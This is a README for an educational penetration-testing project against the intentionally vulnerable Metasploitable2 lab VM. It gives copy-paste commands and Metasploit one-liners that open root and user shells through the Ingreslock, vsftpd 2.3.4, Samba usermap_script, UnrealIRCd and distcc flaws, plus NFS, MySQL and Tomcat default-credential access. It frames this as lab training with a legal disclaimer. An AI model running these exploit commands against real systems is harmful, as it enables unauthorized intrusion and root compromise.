<div align="center">

<img src="msflogo.png" alt="Metasploit Framework"/>

# Metasploitable2 Comprehensive Penetration Testing Project

**Complete Penetration Testing Suite - Automated & Manual Exploitation Framework**

[![Target](https://img.shields.io/badge/Target-Metasploitable2-red)](https://sourceforge.net/projects/metasploitable/)
[![Status](https://img.shields.io/badge/Status-Complete-success)](https://github.com/mr-bala-kavi/pentest-metasploitable2)
[![IP](https://img.shields.io/badge/IP-192.168.81.129-blue)]()
[![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-purple)](https://www.kali.org/)
[![Metasploit](https://img.shields.io/badge/Metasploit-Framework-orange)](https://www.metasploit.com/)
[![License](https://img.shields.io/badge/License-Educational-yellow)]()

*Comprehensive penetration testing assessment with automated phases, detailed documentation, and manual exploitation guides*

[Features](#-features) •
[Quick Start](#-quick-start) •
[Key Findings](#-key-findings) •
[Documentation](#-documentation) •
[Commands](#-manual-testing-commands) •
[Disclaimer](#-legal-disclaimer)

</div>

---

## 📋 Table of Contents

- [Overview](#-overview)
- [Features](#-features)
- [Key Findings](#-key-findings)
- [Project Structure](#-project-structure)
- [Quick Start](#-quick-start)
- [Automated Testing](#-automated-testing-phases)
- [Manual Testing Commands](#-manual-testing-commands)
- [Documentation](#-documentation)
- [Exploitation Summary](#-exploitation-summary)
- [Tools Used](#-tools-used)
- [Vulnerability Coverage](#-vulnerability-coverage)
- [Learning Objectives](#-learning-objectives)
- [Remediation](#-remediation)
- [Troubleshooting](#-troubleshooting)
- [Contributing](#-contributing)
- [Legal Disclaimer](#-legal-disclaimer)
- [References](#-references)

---

## 🎯 Overview

This repository contains a **comprehensive penetration testing framework** for **Metasploitable2**, featuring both **automated exploitation** and **manual testing guides**. The project demonstrates professional penetration testing methodologies with complete documentation.

### What's Included

**Automated Framework:**
- Phase-based penetration testing automation (Recon → Vuln Assessment → Exploitation → Reporting)
- Pre-configured Metasploit resource files
- Professional HTML, Markdown, and executive summary reports
- Comprehensive logging and audit trails

**Manual Testing Documentation:**
- Complete command reference for all exploitations
- Step-by-step exploitation guides
- Copy-paste ready commands
- Troubleshooting guides

### Assessment Results

- **Target System:** Metasploitable2 (Ubuntu 8.04)
- **Target IP:** 192.168.81.129
- **Assessment Date:** January 10-11, 2026
- **Overall Risk:** 🔴 **CRITICAL** - System Fully Compromised
- **Successful Exploits:** 9 out of 13 attempts (69% success rate)
- **Open Ports:** 30
- **Total Vulnerabilities:** 23 (9 Critical, 11 High, 5 Medium)

---

## ✨ Features

### 🤖 Automated Penetration Testing

- **Phase-Based Execution**: 5 phases from reconnaissance to reporting
- **Automated Reconnaissance**: Full port scanning with Nmap
- **Vulnerability Assessment**: Automated CVE mapping and severity classification
- **Exploitation Framework**: Pre-configured Metasploit resource files for 12+ vulnerabilities
- **Professional Reporting**: HTML, Markdown, and executive summary reports
- **Comprehensive Logging**: Detailed audit trails and timestamped activity logs
- **Interactive Controls**: Safety confirmations and manual oversight

### 📝 Manual Testing Documentation

- **Complete Command Reference** (`commands.md`): All commands used in testing
- **Step-by-Step Guides**: Detailed exploitation instructions
- **Copy-Paste Ready**: Quick commands for immediate testing
- **Multiple Methods**: Both Metasploit and manual exploitation techniques
- **Troubleshooting Section**: Solutions to common issues

### 🎯 Comprehensive Coverage

- **9 Successful Exploitations** with detailed documentation
- **3 Root Shell Access Methods** (Ingreslock, vsftpd, Samba)
- **2 User Shell Access Methods** (UnrealIRCd, Distcc)
- **Full Database Access** (MySQL without password)
- **Admin Panel Access** (Tomcat Manager)
- **Complete Filesystem Exposure** (NFS)

### 📚 Educational Value

- Perfect for learning penetration testing
- Demonstrates real-world vulnerabilities
- Includes both automated and manual techniques
- Comprehensive remediation guidance
- Professional reporting examples

---

## 🔥 Key Findings

### Critical Vulnerabilities (9 Total)

| # | Vulnerability | Port | CVE | Impact | Status |
|---|---------------|------|-----|--------|--------|
| 1 | Ingreslock Backdoor | 1524 | N/A | Root Shell | ✅ Exploited |
| 2 | vsftpd 2.3.4 Backdoor | 21 | CVE-2011-2523 | Root Shell | ✅ Exploited |
| 3 | Samba usermap_script | 139/445 | CVE-2007-2447 | Root Shell | ✅ Exploited |
| 4 | UnrealIRCd 3.2.8.1 Backdoor | 6667 | CVE-2010-2075 | Shell Access | ✅ Exploited |
| 5 | Distcc RCE | 3632 | CVE-2004-2687 | Shell Access | ✅ Exploited |
| 6 | NFS Root Export | 2049 | Misconfiguration | Filesystem Access | ✅ Confirmed |
| 7 | MySQL No Authentication | 3306 | Misconfiguration | DB Root Access | ✅ Exploited |
| 8 | Tomcat Weak Credentials | 8180 | Default Creds | Manager Access | ✅ Exploited |
| 9 | Apache 2.2.8 Multiple Vulns | 80 | Multiple | Various Vectors | ✅ Confirmed |

### Statistics

```
Total Vulnerabilities:        23
├─ Critical:                  9 (39%)
├─ High:                     11 (48%)
└─ Medium:                    3 (13%)

Exploitation Attempts:        13
├─ Successful:                9 (69%)
└─ Failed:                    4 (31%)

Access Achieved:
├─ Root Shells:               3 methods
├─ User Shells:               2 methods
├─ Database Access:           1 (MySQL root)
├─ Admin Panels:              1 (Tomcat Manager)
└─ Filesystem:                1 (NFS export)
```

---

## 📁 Project Structure

```
pentest-metasploitable2/
│
├── 📄 README.md                      # This comprehensive guide
├── 📄 QUICK_REFERENCE.txt           # Quick command reference
├── 📄 SESSION_SUMMARY_20260111.txt  # Detailed session summary
├── 🖼️ msflogo.png                    # Project logo
│
├── 📂 scripts/                       # Automated Testing Scripts
│   ├── config.sh                     # Central configuration
│   ├── master.sh                     # Main orchestration script
│   ├── phase1_recon.sh              # Reconnaissance automation
│   ├── phase2_vuln.sh               # Vulnerability assessment
│   ├── phase3_prep.sh               # Exploitation preparation
│   ├── phase4_exploit.sh            # Exploitation execution
│   └── phase5_report.sh             # Report generation
│
├── 📂 recon/                         # Reconnaissance Results
│   ├── nmap_*.txt                   # Nmap scan results
│   ├── nmap_full.xml                # XML format for parsing
│   ├── open_ports.txt               # Port listing
│   └── recon_summary.txt            # Summary report
│
├── 📂 vulns/                         # Vulnerability Analysis
│   ├── vulnerability_summary.txt     # Prioritized vuln list
│   ├── vulnerability_analysis.txt    # Detailed analysis
│   └── known_vulns_db.txt           # CVE database
│
├── 📂 exploits/                      # Exploitation Materials
│   ├── logs/                        # Individual exploit logs
│   │   ├── 01_ingreslock.txt
│   │   ├── 02_vsftpd.txt
│   │   ├── 03_samba.txt
│   │   ├── 04_unrealircd_backdoor.txt
│   │   ├── 05_distcc_rce.txt
│   │   ├── 06_nfs_export.txt
│   │   ├── 07_tomcat_weak_creds.txt
│   │   ├── 08_mysql_no_auth.txt
│   │   ├── 09_apache_vulns.txt
│   │   └── exploitation_summary.txt
│   │
│   ├── payloads/                    # Manual Testing Commands
│   │   └── commands.md              # Complete command reference
│   │
│   └── resource_files/              # Metasploit Resources
│       ├── 00_master_exploit.rc     # Master resource file
│       └── *.rc                     # Individual exploit modules
│
├── 📂 reports/                       # Generated Reports
│   ├── pentest_report_*.html        # Professional HTML report
│   ├── pentest_report_*.md          # Technical markdown report (503 lines)
│   └── executive_summary_*.txt      # Executive summary
│
└── 📂 logs/                          # Activity Logs
    ├── pentest_*.log                # Timestamped execution logs
    └── audit_*.log                  # Audit trail logs
```

---

## 🚀 Quick Start

### Prerequisites

```bash
# Required: Kali Linux or compatible penetration testing distribution
# Pre-installed tools needed:
- nmap
- msfconsole (Metasploit Framework)
- netcat
- mysql-client
- postgresql-client
- basic utilities (awk, sed, grep)
```

### Setup

1. **Clone the repository**:
```bash
cd ~
git clone https://github.com/mr-bala-kavi/pentest-metasploitable2.git
cd pentest-metasploitable2
```

2. **Set executable permissions**:
```bash
chmod +x scripts/*.sh
```

3. **Verify target connectivity**:
```bash
ping -c 3 192.168.81.129
```

4. **Optional: Customize configuration**:
```bash
# Edit target IP if different
nano scripts/config.sh
# Change: export TARGET_IP="192.168.81.129"
```

### Quick Test - Get Instant Root Shell

```bash
# Direct root shell via Ingreslock backdoor (no tools required!)
nc 192.168.81.129 1524

# Verify access
id
whoami
# Output: root
```

---

## 🤖 Automated Testing Phases

### Using the Master Script (Recommended)

```bash
cd ~/pentest-metasploitable2/scripts
./master.sh
```

This launches an interactive menu with options to:
- Run individual phases (1-5)
- Execute all phases sequentially
- Check current status
- Review logs

### Phase-by-Phase Execution

```bash
# Run specific phases
./master.sh 1              # Phase 1: Reconnaissance (5-10 min)
./master.sh 2              # Phase 2: Vulnerability Assessment (2-3 min)
./master.sh 3              # Phase 3: Exploitation Prep (1 min)
./master.sh 4              # Phase 4: Exploitation (5-10 min) - REQUIRES CONFIRMATION
./master.sh 5              # Phase 5: Report Generation (1-2 min)

# Run all phases
./master.sh all
```

### Phase Descriptions

#### Phase 1: Reconnaissance 🔍
**Duration**: ~5-10 minutes

- Quick port scan (top 1000 ports)
- Full port scan (all 65535 ports)
- Service version detection
- OS fingerprinting
- NSE vulnerability scanning

**Output**: `recon/` directory with scan results

#### Phase 2: Vulnerability Assessment 🎯
**Duration**: ~2-3 minutes

- CVE mapping
- Severity classification
- Exploit module identification
- Attack prioritization

**Output**: `vulns/` directory with analysis

#### Phase 3: Exploitation Preparation 📝
**Duration**: ~1 minute

- Generates Metasploit resource files
- Creates exploitation documentation
- Produces quick reference guides

**Output**: `exploits/resource_files/*.rc`

#### Phase 4: Exploitation 💥
**Duration**: ~5-10 minutes

**⚠️ REQUIRES EXPLICIT CONFIRMATION**

- Automatic exploitation via Metasploit
- Session management
- Post-exploitation enumeration

**Output**: `exploits/logs/` with detailed results

#### Phase 5: Reporting 📊
**Duration**: ~1-2 minutes

- HTML report with dashboard
- Markdown technical report
- Executive summary

**Output**: `reports/` directory with professional reports

---

## 💻 Manual Testing Commands

For step-by-step manual exploitation without automation, see the complete command reference:

**📘 [Complete Commands Guide](exploits/payloads/commands.md)**

### Quick Win Commands

```bash
# Replace with your target IP
TARGET=192.168.81.129

# 1. Get root shell via Ingreslock backdoor
nc $TARGET 1524

# 2. Test vsftpd backdoor
telnet $TARGET 21
USER backdoor:)
PASS anything
# Then: nc $TARGET 6200

# 3. Access MySQL without password
mysql -h $TARGET -u root --skip-ssl -e "SHOW DATABASES;"

# 4. Check NFS exports
showmount -e $TARGET

# 5. Test Tomcat credentials
curl -u tomcat:tomcat http://$TARGET:8180/manager/html -I

# 6. Run Nikto web scan
nikto -h http://$TARGET
```

### Metasploit One-Liners

```bash
# vsftpd backdoor
msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS 192.168.81.129; exploit"

# Samba usermap_script
msfconsole -q -x "use exploit/multi/samba/usermap_script; set RHOSTS 192.168.81.129; set LHOST eth0; exploit"

# UnrealIRCd backdoor
msfconsole -q -x "use exploit/unix/irc/unreal_ircd_3281_backdoor; set RHOSTS 192.168.81.129; set LHOST eth0; exploit"

# DistCC exploitation
msfconsole -q -x "use exploit/unix/misc/distcc_exec; set RHOSTS 192.168.81.129; set LHOST eth0; exploit"
```

### Using Resource Files

```bash
# Run all exploits
msfconsole -r exploits/resource_files/00_master_exploit.rc

# Run individual exploit
msfconsole -r exploits/resource_files/01_vsftpd_backdoor.rc
```

### Default Credentials

| Service | Username | Password |
|---------|----------|----------|
| SSH | msfadmin | msfadmin |
| Tomcat | tomcat | tomcat |
| PostgreSQL | postgres | postgres |
| MySQL | root | *(blank)* |
| VNC | N/A | password |

---

## 📚 Documentation

### Main Documents

1. **[README.md](README.md)** (This File)
   - Complete project overview
   - Quick start guide
   - Both automated and manual testing

2. **[commands.md](exploits/payloads/commands.md)**
   - **Complete manual testing guide**
   - All commands used in penetration testing
   - Step-by-step exploitation instructions
   - Copy-paste ready commands
   - Troubleshooting guide

3. **[Penetration Test Report](reports/pentest_report_20260111_updated.md)**
   - 503-line professional report
   - Executive summary
   - Detailed findings
   - Remediation recommendations
   - Impact assessment

4. **[Quick Reference](QUICK_REFERENCE.txt)**
   - Quick command reference
   - All successful exploits
   - Credentials discovered
   - Port summary

5. **[Session Summary](SESSION_SUMMARY_20260111.txt)**
   - Detailed statistics
   - Session progression
   - Files created
   - Key achievements

### Individual Exploit Logs

Detailed documentation for each exploitation in `exploits/logs/`:

- `01_ingreslock.txt` - Ingreslock backdoor (ROOT)
- `02_vsftpd.txt` - vsftpd 2.3.4 backdoor (ROOT)
- `03_samba.txt` - Samba usermap_script (ROOT)
- `04_unrealircd_backdoor.txt` - UnrealIRCd backdoor
- `05_distcc_rce.txt` - Distcc command execution
- `06_nfs_export.txt` - NFS misconfiguration
- `07_tomcat_weak_creds.txt` - Tomcat weak credentials
- `08_mysql_no_auth.txt` - MySQL no authentication
- `09_apache_vulns.txt` - Apache multiple vulnerabilities

---

## 💥 Exploitation Summary

### ✅ Successfully Exploited (9 Total)

#### 1. Ingreslock Backdoor → 🔴 ROOT SHELL
```bash
nc 192.168.81.129 1524
# Result: Immediate root shell access
```

#### 2. vsftpd 2.3.4 Backdoor (CVE-2011-2523) → 🔴 ROOT SHELL
```bash
# Trigger backdoor with username containing ":)"
telnet 192.168.81.129 21
USER backdoor:)
PASS anything
# Then: nc 192.168.81.129 6200
```

#### 3. Samba usermap_script (CVE-2007-2447) → 🔴 ROOT SHELL
```ruby
# Metasploit
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.81.129
exploit
```

#### 4. UnrealIRCd 3.2.8.1 (CVE-2010-2075) → 🟡 SHELL
```ruby
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.81.129
set PAYLOAD cmd/unix/bind_perl
exploit
```

#### 5. Distcc v1 (CVE-2004-2687) → 🟡 SHELL
```ruby
use exploit/unix/misc/distcc_exec
set RHOSTS 192.168.81.129
exploit
```

#### 6. NFS Root Export → 🔴 CRITICAL
```bash
showmount -e 192.168.81.129
# Output: / * (entire filesystem exported!)
mount -t nfs 192.168.81.129:/ /mnt/nfs
```

#### 7. MySQL No Authentication → 🔴 DB ROOT
```bash
mysql -h 192.168.81.129 -u root --skip-ssl
# Databases: dvwa, metasploit, owasp10, tikiwiki
```

#### 8. Tomcat Weak Credentials → 🟡 MANAGER ACCESS
```bash
# Credentials: tomcat:tomcat
curl -u tomcat:tomcat http://192.168.81.129:8180/manager/html
```

#### 9. Apache 2.2.8 → 🟡 MULTIPLE VECTORS
```bash
nikto -h http://192.168.81.129
# Multiple vulnerabilities: XST, directory indexing, phpMyAdmin, etc.
```

---

## 🛠️ Tools Used

- **Nmap** - Network scanning and service enumeration
- **Metasploit Framework** - Exploitation and payload delivery
- **Netcat** - Manual connection testing and shells
- **MySQL Client** - Database enumeration
- **PostgreSQL Client** - Database testing
- **Nikto** - Web vulnerability scanning
- **Curl** - HTTP testing and authentication
- **Showmount** - NFS enumeration
- **Custom Bash Scripts** - Automation and reporting

---

## 🐛 Vulnerability Coverage

### By Severity

**Critical (9):**
- 6 with root shell access
- 1 complete filesystem exposure
- 1 full database access
- 1 admin panel access

**High (11):**
- Java RMI Registry
- R-Services (rsh/rlogin/rexec)
- PostgreSQL weak auth
- VNC weak password
- *...and more*

**Medium (3):**
- X11 server exposed
- Telnet weak credentials
- Various misconfigurations

### By Port

```
Open Ports: 30

Critical Services:
21    - vsftpd 2.3.4 (BACKDOORED)
139   - Samba 3.0.20 (CVE-2007-2447)
445   - Samba 3.0.20 (CVE-2007-2447)
1524  - Ingreslock backdoor (ROOT SHELL)
2049  - NFS (root filesystem exported)
3306  - MySQL 5.0.51a (NO PASSWORD)
3632  - Distcc v1 (CVE-2004-2687)
6667  - UnrealIRCd 3.2.8.1 (BACKDOORED)
8180  - Tomcat 5.5 (WEAK CREDS)
```

---

## 🎓 Learning Objectives

This project demonstrates:

### Reconnaissance
- ✅ Port scanning techniques (Nmap)
- ✅ Service enumeration
- ✅ Banner grabbing
- ✅ Vulnerability scanning

### Exploitation
- ✅ Backdoored software identification
- ✅ Command injection vulnerabilities
- ✅ Authentication bypass techniques
- ✅ Misconfiguration exploitation
- ✅ Default credential testing

### Post-Exploitation
- ✅ Privilege escalation
- ✅ Persistence mechanisms
- ✅ Data exfiltration
- ✅ Lateral movement

### Professional Skills
- ✅ Professional documentation
- ✅ Executive summaries
- ✅ Remediation recommendations
- ✅ Risk assessment
- ✅ Report generation

---

## 🔒 Remediation

### Emergency Actions (Immediate)

```bash
# 1. Disconnect from network
ifconfig eth0 down

# 2. Disable NFS exports
echo "" > /etc/exports
service nfs-kernel-server restart

# 3. Set MySQL root password
mysql -u root -e "UPDATE mysql.user SET password=PASSWORD('Strong Pass123!') WHERE user='root'; FLUSH PRIVILEGES;"

# 4. Change Tomcat credentials
vi /etc/tomcat/tomcat-users.xml

# 5. Close port 1524
netstat -tulpn | grep 1524
kill -9 <PID>

# 6. Disable distcc
service distcc stop
update-rc.d distcc remove
```

### Critical Actions (Within 24-48 hours)

- Replace vsftpd 2.3.4 with clean version 3.0+
- Update Samba to version 3.6+
- Replace UnrealIRCd with verified version 3.2.10+
- Update Apache to 2.4.54+
- Update PHP to 8.x
- Implement firewall rules
- Enable comprehensive logging

### Long-Term Strategic Actions

- Regular security updates and patch management
- Implement vulnerability scanning schedule
- Quarterly penetration testing
- Security awareness training
- Incident response plan development
- Network segmentation
- Zero trust architecture implementation

**For complete remediation guidance, see:** [Penetration Test Report](reports/pentest_report_20260111_updated.md)

---

## 🛠️ Troubleshooting

### Target Not Reachable

```bash
# Verify VM is running
ping 192.168.81.129

# Check network configuration
ifconfig eth0
route -n

# Verify VM network adapter (NAT/Bridged/Host-Only)
```

### Metasploit Issues

```bash
# Update Metasploit
sudo msfupdate

# Rebuild database
sudo msfdb reinit

# Check PostgreSQL
sudo systemctl status postgresql
sudo systemctl start postgresql
```

### Permission Errors

```bash
# Make scripts executable
chmod +x scripts/*.sh

# Check directory permissions
ls -la ~/pentest-metasploitable2
```

### MySQL SSL Errors

```bash
# Use these flags to bypass SSL issues
mysql -h 192.168.81.129 -u root --skip-ssl --ssl-mode=DISABLED
```

### NFS Mount Fails

```bash
# Try different NFS versions
mount -t nfs -o vers=3,nolock 192.168.81.129:/ /mnt/nfs
mount -t nfs -o vers=2 192.168.81.129:/ /mnt/nfs

# Install nfs-common if needed
sudo apt install nfs-common
```

---

## 🤝 Contributing

This is an educational penetration testing framework. Contributions are welcome!

### Ways to Contribute

- 🐛 Report issues or bugs
- 📝 Improve documentation
- 💡 Add new exploitation techniques
- 🔧 Fix errors or enhance scripts
- 🌟 Share knowledge and tutorials

### Contributing Guidelines

1. Fork the repository
2. Create a feature branch (`git checkout -b feature/NewExploit`)
3. Commit your changes (`git commit -m 'Add new exploit'`)
4. Push to the branch (`git push origin feature/NewExploit`)
5. Open a Pull Request

**Please ensure contributions:**
- Follow ethical hacking guidelines
- Include proper documentation
- Test thoroughly in lab environments
- Do not include zero-day exploits

---

## ⚠️ Legal Disclaimer

### IMPORTANT NOTICE

This project is for **EDUCATIONAL PURPOSES ONLY**. The techniques and tools demonstrated are intended for:

- ✅ **Authorized security testing** in controlled environments
- ✅ **Learning penetration testing concepts**
- ✅ **Practicing on intentionally vulnerable systems** (Metasploitable2)
- ✅ **Security research and education**

### ❌ Prohibited Uses

- ❌ **Unauthorized access** to computer systems
- ❌ **Illegal hacking activities**
- ❌ **Malicious purposes**
- ❌ **Attacking systems without explicit permission**

### Legal Warning

**Unauthorized access to computer systems is ILLEGAL** and punishable by law in most countries:

- 🇺🇸 Computer Fraud and Abuse Act (CFAA) - USA
- 🇬🇧 Computer Misuse Act - UK
- 🇪🇺 Various cybercrime laws - EU
- 🌍 Similar laws worldwide

### Responsible Use

- ⚖️ **Only test systems you own** or have **explicit written permission** to test
- 📋 **Follow responsible disclosure** guidelines
- 🔒 **Protect sensitive information**
- 📚 **Use for education** and improving security
- 🤝 **Respect ethical boundaries**

### No Warranty

```
THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT.

Use of this software for attacking targets without prior mutual consent is
illegal. It is the end user's responsibility to obey all applicable local,
state, and federal laws.

Developers assume no liability and are not responsible for any misuse or
damage caused by this program.
```

**By using this repository, you agree to use it responsibly and legally.**

---

## 📚 References

### Metasploitable2 Resources

- [Rapid7: Metasploitable2 Guide](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Metasploitable2 Download](https://sourceforge.net/projects/metasploitable/)
- [OWASP Vulnerable Web Applications](https://owasp.org/www-project-vulnerable-web-applications-directory/)

### CVE References

- [CVE-2011-2523 - vsftpd Backdoor](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)
- [CVE-2007-2447 - Samba Command Execution](https://nvd.nist.gov/vuln/detail/CVE-2007-2447)
- [CVE-2010-2075 - UnrealIRCd Backdoor](https://nvd.nist.gov/vuln/detail/CVE-2010-2075)
- [CVE-2004-2687 - DistCC Vulnerability](https://nvd.nist.gov/vuln/detail/CVE-2004-2687)

### Security Tools

- [Metasploit Framework](https://www.metasploit.com/)
- [Nmap](https://nmap.org/)
- [Kali Linux](https://www.kali.org/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)

### Learning Resources

- [Offensive Security: PWK Course](https://www.offensive-security.com/pwk-oscp/)
- [HackTheBox](https://www.hackthebox.eu/)
- [TryHackMe](https://tryhackme.com/)
- [PentesterLab](https://pentesterlab.com/)
- [Penetration Testing Execution Standard](http://www.pentest-standard.org/)

---

## 📊 Project Statistics

```
Documentation:               2,000+ lines
Exploitation Attempts:       13
Success Rate:                69%
Successful Exploits:         9
Documentation Files:         20+
Exploit Logs:                9 detailed logs
Main Report:                 503 lines
Vulnerabilities Found:       23
Critical Vulnerabilities:    9
Project Duration:            2 days
CVEs Covered:                4+ major CVEs
```

---

## 🏆 Achievement Badges

![Exploits](https://img.shields.io/badge/Successful%20Exploits-9-success)
![Root Shells](https://img.shields.io/badge/Root%20Shells-3-critical)
![User Shells](https://img.shields.io/badge/User%20Shells-2-important)
![DB Access](https://img.shields.io/badge/Database%20Access-1-warning)
![Documentation](https://img.shields.io/badge/Documentation-Complete-informational)

---

## 📞 Contact & Support

### Author Information

- **Author:** Mr. Balakavi
- **GitHub:** [@mr-bala-kavi](https://github.com/mr-bala-kavi)
- **Repository:** [pentest-metasploitable2](https://github.com/mr-bala-kavi/pentest-metasploitable2)

### Questions or Issues?

- 🐛 **Issues:** [GitHub Issues](https://github.com/mr-bala-kavi/pentest-metasploitable2/issues)
- 💬 **Discussions:** [GitHub Discussions](https://github.com/mr-bala-kavi/pentest-metasploitable2/discussions)

### Stay Updated

- ⭐ **Star this repository** to follow updates
- 👁️ **Watch** for notifications
- 🔄 **Fork** to create your own version

---

## 📄 License

This project is provided for **educational and authorized testing purposes only**.

See [Legal Disclaimer](#-legal-disclaimer) for complete terms.

**Educational use only. Use responsibly and legally.**

---

<div align="center">

### ⚡ Made for Ethical Hacking & Security Education ⚡

**Remember: With great power comes great responsibility**

**Use your skills to make the world more secure, not less.**

![Made for Kali](https://img.shields.io/badge/Made%20for-Kali%20Linux-blue)
![Metasploit](https://img.shields.io/badge/Powered%20by-Metasploit-orange)
![Ethical Hacking](https://img.shields.io/badge/Ethical-Hacking-green)

---

**Last Updated:** January 11, 2026
**Version:** 2.0
**Status:** ✅ Complete

**[⬆ Back to Top](#metasploitable2-comprehensive-penetration-testing-project)**

</div>
